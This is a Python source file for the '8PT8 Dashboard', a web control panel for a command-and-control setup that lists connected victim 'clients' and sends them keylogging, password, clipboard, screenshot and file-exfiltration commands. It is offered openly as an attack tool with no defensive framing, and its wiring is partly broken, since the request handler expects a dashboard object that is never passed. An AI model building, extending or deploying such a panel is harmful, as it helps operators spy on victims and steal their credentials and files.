#!/data/data/com.termux/files/usr/bin/python3
import socket
import threading
import json
import os
from datetime import datetime
from http.server import HTTPServer, SimpleHTTPRequestHandler
import urllib.parse

class Dashboard:
    def __init__(self):
        self.clients = []
        self.data_log = []
        self.commands = []
        self.running = True
        self.c2_server = None
        
    def start_dashboard(self, c2_server=None):
        self.c2_server = c2_server
        # Start HTTP server for dashboard
        server = HTTPServer(('0.0.0.0', 8080), DashboardHandler)
        print("🖥️ Dashboard running on http://0.0.0.0:8080")
        server.serve_forever()

    def exfiltrate_data(self, data):
        """Exfiltrate data from C2 server"""
        if self.c2_server:
            # Send exfiltration command to C2 server
            command = {
                "type": "EXFILTRATE",
                "target": data.get("target", "all"),
                "data_type": data.get("type", "all"),
                "timestamp": datetime.now().isoformat()
            }
            self.c2_server.send_command(command)
            self.data_log.append({
                "type": "exfiltration",
                "data": data,
                "timestamp": datetime.now().isoformat()
            })
            print(f"📁 Exfiltration command sent: {data}")
        else:
            print("⚠️ C2 server not connected")

class DashboardHandler(SimpleHTTPRequestHandler):
    def __init__(self, *args, **kwargs):
        self.dashboard = kwargs.pop('dashboard', None)
        super().__init__(*args, **kwargs)
    
    def do_GET(self):
        if self.path == '/':
            self.send_response(200)
            self.send_header('Content-type', 'text/html')
            self.end_headers()
            self.wfile.write(self.get_dashboard_html().encode('utf-8'))
        elif self.path == '/api/clients':
            self.send_response(200)
            self.send_header('Content-type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({"clients": self.dashboard.clients}).encode('utf-8'))
        elif self.path == '/api/data':
            self.send_response(200)
            self.send_header('Content-type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({"data": self.dashboard.data_log}).encode('utf-8'))
        elif self.path == '/api/commands':
            self.send_response(200)
            self.send_header('Content-type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({"commands": self.dashboard.commands}).encode('utf-8'))
        else:
            self.send_response(404)
            self.end_headers()
    
    def do_POST(self):
        content_length = int(self.headers['Content-Length'])
        post_data = self.rfile.read(content_length)
        data = json.loads(post_data.decode('utf-8'))
        
        if self.path == '/api/command':
            self.dashboard.commands.append(data)
            self.send_response(200)
            self.send_header('Content-type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({"status": "Command sent"}).encode('utf-8'))
        elif self.path == '/api/exfiltrate':
            self.dashboard.exfiltrate_data(data)
            self.send_response(200)
            self.send_header('Content-type', 'application/json')
            self.end_headers()
            self.wfile.write(json.dumps({"status": "Data exfiltrated"}).encode('utf-8'))
        else:
            self.send_response(404)
            self.end_headers()
    
    def get_dashboard_html(self):
        return """
<!DOCTYPE html>
<html>
<head>
    <title>8PT8 Dashboard</title>
    <style>
        body {
            font-family: Arial, sans-serif;
            background-color: #1a1a1a;
            color: #ffffff;
            margin: 0;
            padding: 20px;
        }
        .container {
            max-width: 1200px;
            margin: 0 auto;
        }
        .header {
            text-align: center;
            margin-bottom: 30px;
        }
        .header h1 {
            color: #00ff00;
            font-size: 2em;
        }
        .section {
            background-color: #2a2a2a;
            border: 1px solid #444;
            border-radius: 10px;
            padding: 20px;
            margin-bottom: 20px;
        }
        .section h2 {
            color: #00ff00;
            margin-top: 0;
        }
        .client {
            background-color: #333;
            border: 1px solid #555;
            border-radius: 5px;
            padding: 10px;
            margin-bottom: 10px;
        }
        .client h3 {
            margin-top: 0;
            color: #00ff00;
        }
        .client p {
            margin: 5px 0;
        }
        .command {
            background-color: #333;
            border: 1px solid #555;
            border-radius: 5px;
            padding: 10px;
            margin-bottom: 10px;
        }
        .command h3 {
            margin-top: 0;
            color: #00ff00;
        }
        .command p {
            margin: 5px 0;
        }
        .data {
            background-color: #333;
            border: 1px solid #555;
            border-radius: 5px;
            padding: 10px;
            margin-bottom: 10px;
        }
        .data h3 {
            margin-top: 0;
            color: #00ff00;
        }
        .data p {
            margin: 5px 0;
        }
        .button {
            background-color: #00ff00;
            color: #000;
            border: none;
            padding: 10px 20px;
            border-radius: 5px;
            cursor: pointer;
            font-size: 1em;
        }
        .button:hover {
            background-color: #00cc00;
        }
        .input {
            background-color: #333;
            color: #fff;
            border: 1px solid #555;
            padding: 10px;
            border-radius: 5px;
            font-size: 1em;
            width: 100%;
            box-sizing: border-box;
        }
        .input:focus {
            outline: none;
            border-color: #00ff00;
        }
        .form-group {
            margin-bottom: 15px;
        }
        .form-group label {
            display: block;
            margin-bottom: 5px;
            color: #00ff00;
        }
        .form-group input, .form-group textarea {
            width: 100%;
            box-sizing: border-box;
        }
    </style>
</head>
<body>
    <div class="container">
        <div class="header">
            <h1>🖥️ 8PT8 Dashboard</h1>
            <p>Real-time monitoring and command & control</p>
        </div>
        
        <div class="section">
            <h2>📡 Clients</h2>
            <div id="clients">
                <p>Loading clients...</p>
            </div>
        </div>
        
        <div class="section">
            <h2>📊 Data</h2>
            <div id="data">
                <p>Loading data...</p>
            </div>
        </div>
        
        <div class="section">
            <h2>🖥️ Commands</h2>
            <div id="commands">
                <p>Loading commands...</p>
            </div>
        </div>
        
        <div class="section">
            <h2>📤 Send Command</h2>
            <form id="command-form">
                <div class="form-group">
                    <label for="command-type">Command Type:</label>
                    <select id="command-type" class="input">
                        <option value="KEYLOG">Keylog</option>
                        <option value="PASSWORD">Password</option>
                        <option value="CLIPBOARD">Clipboard</option>
                        <option value="SCREENSHOT">Screenshot</option>
                        <option value="EXFILTRATE">Exfiltrate</option>
                    </select>
                </div>
                <div class="form-group">
                    <label for="command-target">Target Client:</label>
                    <input type="text" id="command-target" class="input" placeholder="Enter client IP or ID">
                </div>
                <div class="form-group">
                    <label for="command-data">Command Data:</label>
                    <textarea id="command-data" class="input" rows="3" placeholder="Enter command data"></textarea>
                </div>
                <button type="submit" class="button">Send Command</button>
            </form>
        </div>
        
        <div class="section">
            <h2>📁 Exfiltrate Data</h2>
            <form id="exfil-form">
                <div class="form-group">
                    <label for="exfil-target">Target Client:</label>
                    <input type="text" id="exfil-target" class="input" placeholder="Enter client IP or ID">
                </div>
                <div class="form-group">
                    <label for="exfil-type">Data Type:</label>
                    <select id="exfil-type" class="input">
                        <option value="keylog">Keylog</option>
                        <option value="password">Password</option>
                        <option value="clipboard">Clipboard</option>
                        <option value="screenshot">Screenshot</option>
                        <option value="file">File</option>
                    </select>
                </div>
                <button type="submit" class="button">Exfiltrate Data</button>
            </form>
        </div>
    </div>
    
    <script>
        function updateClients() {
            fetch('/api/clients')
                .then(response => response.json())
                .then(data => {
                    document.getElementById('clients').innerHTML = data.clients.map(client => `
                        <div class="client">
                            <h3>${client.address}</h3>
                            <p>Connected at: ${client.connected_at}</p>
                        </div>
                    `).join('');
                })
                .catch(error => console.error('Error:', error));
        }
        
        function updateData() {
            fetch('/api/data')
                .then(response => response.json())
                .then(data => {
                    document.getElementById('data').innerHTML = data.data.map(item => `
                        <div class="data">
                            <h3>${item.type}</h3>
                            <p>Data: ${item.data}</p>
                            <p>Timestamp: ${item.timestamp}</p>
                        </div>
                    `).join('');
                })
                .catch(error => console.error('Error:', error));
        }
        
        function updateCommands() {
            fetch('/api/commands')
                .then(response => response.json())
                .then(data => {
                    document.getElementById('commands').innerHTML = data.commands.map(command => `
                        <div class="command">
                            <h3>${command.type}</h3>
                            <p>Target: ${command.target}</p>
                            <p>Data: ${command.data}</p>
                            <p>Timestamp: ${command.timestamp}</p>
                        </div>
                    `).join('');
                })
                .catch(error => console.error('Error:', error));
        }
        
        document.getElementById('command-form').addEventListener('submit', function(e) {
            e.preventDefault();
            const commandType = document.getElementById('command-type').value;
            const commandTarget = document.getElementById('command-target').value;
            const commandData = document.getElementById('command-data').value;
            
            fetch('/api/command', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    type: commandType,
                    target: commandTarget,
                    data: commandData,
                    timestamp: new Date().toISOString()
                })
            })
            .then(response => response.json())
            .then(data => {
                alert('Command sent: ' + data.status);
                updateCommands();
            })
            .catch(error => console.error('Error:', error));
        });
        
        document.getElementById('exfil-form').addEventListener('submit', function(e) {
            e.preventDefault();
            const exfilTarget = document.getElementById('exfil-target').value;
            const exfilType = document.getElementById('exfil-type').value;
            
            fetch('/api/exfiltrate', {
                method: 'POST',
                headers: {
                    'Content-Type': 'application/json',
                },
                body: JSON.stringify({
                    target: exfilTarget,
                    type: exfilType,
                    timestamp: new Date().toISOString()
                })
            })
            .then(response => response.json())
            .then(data => {
                alert('Data exfiltrated: ' + data.status);
                updateData();
            })
            .catch(error => console.error('Error:', error));
        });
        
        // Update dashboard every 5 seconds
        setInterval(() => {
            updateClients();
            updateData();
            updateCommands();
        }, 5000);
        
        // Initial update
        updateClients();
        updateData();
        updateCommands();
    </script>
</body>
</html>
"""

if __name__ == "__main__":
    dashboard = Dashboard()
    dashboard.start_dashboard()
